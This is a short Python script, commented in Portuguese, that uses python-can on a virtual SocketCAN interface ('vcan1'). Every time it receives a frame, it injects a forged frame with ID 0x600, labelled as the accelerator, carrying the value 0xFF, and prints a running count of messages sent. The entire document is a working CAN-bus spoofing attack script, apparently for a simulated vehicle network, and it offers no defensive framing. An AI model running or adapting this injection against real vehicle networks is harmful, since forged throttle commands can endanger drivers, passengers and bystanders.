import can

bus = can.interface.Bus(channel='vcan1', bustype='socketcan')
contador = 0

while True:
    msg = bus.recv()
    attack = can.Message(arbitration_id=0x600, #acelerador
                             data=[0xFF, 0x00, 0x00, 0x00],
                             is_extended_id=False)
        
    bus.send(attack)
    contador += 1
    print(f"\rMensagens enviadas: {contador} vezes", end="", flush=True)
    
